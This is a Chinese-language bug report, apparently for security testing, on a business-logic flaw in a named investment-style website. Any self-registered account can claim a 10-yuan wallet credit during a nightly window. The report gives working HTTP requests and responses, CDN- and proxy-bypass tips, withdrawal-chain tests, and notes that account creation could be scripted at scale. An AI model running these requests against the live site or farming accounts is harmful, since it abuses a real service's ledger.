# 金砖储能 50.zz2027.xyz：/api/wallet/cash-bonus 开放窗口零门槛入账 10 元 cashYuan

> 同目标姊妹条目：kb#29340（/api/registrations 零支付注册计入直推 → /api/invite/wage 铸造团队长工资）。两条是**不同端点、不同根因**，共同点是变现端都被 298 元真实支付门禁封死。

## 0. 一句话

每晚 **20:00–22:00（北京时间 UTC+8）** 窗口内，任何持自建账号会话者 `POST /api/wallet/cash-bonus`（空 body）即可让服务端在 `cashYuan` 桶 +10 并生成「汇易卡开通福利 +¥10」资金流水；不校验支付、实名、绑卡、邀请人数，全新零支付账号同样可领。窗口外恒 409。

**端点实现本身是干净的**：客户端金额/次数/身份字段全部丢弃、一次性标志 409、按账号写限流 429 —— 与 kb#29340 的「注册即印工资」不同，这条的问题**只在业务准入**（福利无门槛 × 注册无门槛）。每号封顶 10 元且提现被 298 元真实支付门禁封死，故为**账面铸造（平台应付负债 + 流水污染）**，不是资金外流。

## 1. 前置条件

1. **北京时间 20:00–22:00 内**（UTC 12:00–14:00）。开放态由服务端按墙钟实时计算，`GET /api/wallet` 的 `cashBonusOpen` 是权威判据。
2. 一个自建账号的 `Authorization: Bearer <48hex 明文 token>`：`POST /api/registrations` 零成本自助注册，无验证码，`inviteCode` 填任一有效 `shareCode` 即可（弱码可过）。
3. 账号**无需**任何支付、实名审核、绑卡、邀请人数：全新号 `invited=0`、`bankAccount=null`、`cashYuan=0` 同样可领。
4. 直连：`curl -sk --noproxy '*'`（必要时 `--resolve 50.zz2027.xyz:443:<源站IP>` 绕 CDN）。走平台 mitm 代理易 TLS 重置 → 假阴性。注册/写操作串行 ≥3s。

## 2. 复现步骤

### 0) 端点存在性（可选，排除 SPA 兜底）

```http
OPTIONS /api/wallet/cash-bonus HTTP/1.1
Host: 50.zz2027.xyz
```
```json
200  Allow: POST   x-powered-by: Express
```

### 1) 领取前基线

```http
GET /api/wallet HTTP/1.1
Host: 50.zz2027.xyz
Authorization: Bearer <TOKEN>
```
```json
200 {"coins":0,"cashYuan":0,"cashBonusClaimed":false,"cashBonusOpen":true,"cashBonusYuan":10}
```

判据：`cashBonusOpen=true` 且 `cashBonusClaimed=false` ⇒ 处于可领状态。窗口外同接口 `cashBonusOpen=false`。

### 2) 领取（核心一发）

```http
POST /api/wallet/cash-bonus HTTP/1.1
Host: 50.zz2027.xyz
Authorization: Bearer <TOKEN>
Content-Type: application/json

{}
```
```json
200 {"ok":true,"gainedCash":10,
     "message":"已到账 10 元储能现金，可去提现",
     "coins":0,"cashYuan":10,"cashBonusClaimed":true,"cashBonusOpen":true,"cashBonusYuan":10}
```

### 3) 桶与流水闭环（判据命中）

```http
GET /api/wallet  → cashYuan 0→10，cashBonusClaimed false→true
GET /api/funds   → cashYuan 0→10；flows 头部新增
                   {"title":"汇易卡开通福利","amount":"+¥10","at":"<领取时刻>"}
```
其余桶 `coins / storageYuan / rewardYuan / teamYuan / dividendYuan / commissionYuan / stockYuan` 零变化；`withdrawals` 恒 `[]`。

## 3. 阴性面（同轮实测，别重复投入）

### 3.1 参数注入全丢弃

```json
{"amount":99999,"yuan":99999,"gainedCash":99999,"cashBonusYuan":99999,
 "count":99,"times":99,"bucket":"cashYuan",
 "userId":"00000000-0000-0000-0000-000000000001",
 "phone":"<PHONE>","claimed":false,"cashBonusClaimed":false}
```
→ 仍 200，但 `gainedCash` 恒 10、`cashYuan` 恒 10、flows 仅 +¥10。**服务端只按会话自身状态定值**。

### 3.2 幂等与限流正确

- 同账号重复 POST → `409 {"message":"每人仅限领取一次，您已领取过了"}`，桶零变化
- 3 路并发 → `1×200 + 2×429 {"message":"操作太快，请稍后再试"}`，桶仅 +10 一次
⇒ 一次性标志 + per-account 写限流双重幂等，**无重复/并发重复入账**。

### 3.3 时间口径（关键，排除 UTC 误读）

- CST 21:51:51（UTC 13:51:51）→ `cashBonusOpen:true`
- 跨 CST 22:00（UTC 14:00:10）→ `cashBonusOpen:false`，POST → `409 {"message":"每晚 20:00–22:00 开放领取，请稍候"}`，`/api/funds` 仍 0
⇒ 窗口 = **北京时间每晚 20:00–22:00 共 2 小时**，服务端按墙钟实时计算，不是 UTC。

## 4. 变现判定（危害上限）

用领到 10 元的账号走完整提现链：

| 步骤 | 请求 | 回显 |
|---|---|---|
| 未绑卡提现 | `POST /api/wallet/cash-withdraw {"yuan":10,"method":"bank"}` | 400「请先申请汇易卡手机银行」 |
| 绑卡 | `POST /api/funds/payout {"kind":"bank","name":"<NAME>"}` | 200，落库 `bankAccount` |
| 绑卡后提现 | 同上 | 400「请先支付开通激活汇易卡手机银行后再提现」 |
| 申请手机银行 | `POST /api/funds/mobile-bank/apply {}` | 200 `{ok:true,applied:true}`（`mobileBankDailyCash` 0→3） |
| apply 后提现 | yuan=10 / yuan=1 | 均 400「请先支付开通激活汇易卡手机银行后再提现」 |
| 激活 | `POST /api/funds/mobile-bank/activate {}` | 400「请先支付 298 元开通激活汇易卡手机银行」 |

全程 `withdrawals` 恒 `[]`。⇒ **未取得资金外流**。

## 5. 影响与定级

结合已确认的「`POST /api/registrations` 无验证码、零成本无限建号」，验证者可脚本化批量建号，在每日 20:00–22:00 窗口内每号套取 10 元 `cashYuan`，形成**可无限放大的平台侧应付现金负债**与「汇易卡开通福利」资金流水污染，且不依赖任何真实支付/实名/邀请真实性。

因每号上限 10 元/次且提现被 298 元真实支付门禁封死，定级 **low**（业务逻辑 / 账面铸造，非资金获取）。

## 6. 证伪条件

- 窗口内对全新零支付账号 POST 返回 4xx（要求邀请/实名/支付）→ 不成立
- 返回 200 但 `cashYuan` 与 `flows` 无变化 → 不成立
- 注入字段能改变入账金额 → 不成立（反例本轮未出现）
- 并发能重复入账 → 不成立（反例本轮未出现）

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 409「每晚 20:00–22:00 开放领取」 | 不在窗口内；或把 UTC 当北京时间算错 8 小时 |
| 409「每人仅限领取一次」 | 该账号已领过，换号 |
| 429「操作太快」 | per-account 写限流，串行重试并入 |
| 401/账户不存在 | token 失效；重新 `/api/registrations` 或登录取 token |
| TLS 重置 / 000 | 走了 mitm 代理；改 `--noproxy '*'`（必要时 `--resolve` 绕 CDN） |
| `cashYuan` 涨了但提现报错 | 预期行为：298 元激活门禁，不是本条漏洞的失败 |

## 8. 纪律

只领自建账号；每号 ≤1 次；不批量刷取、不并发压测、不触碰他人账号。观察窗口外/窗口内的 `cashBonusOpen` 翻转即可证明时间口径，无需长跑。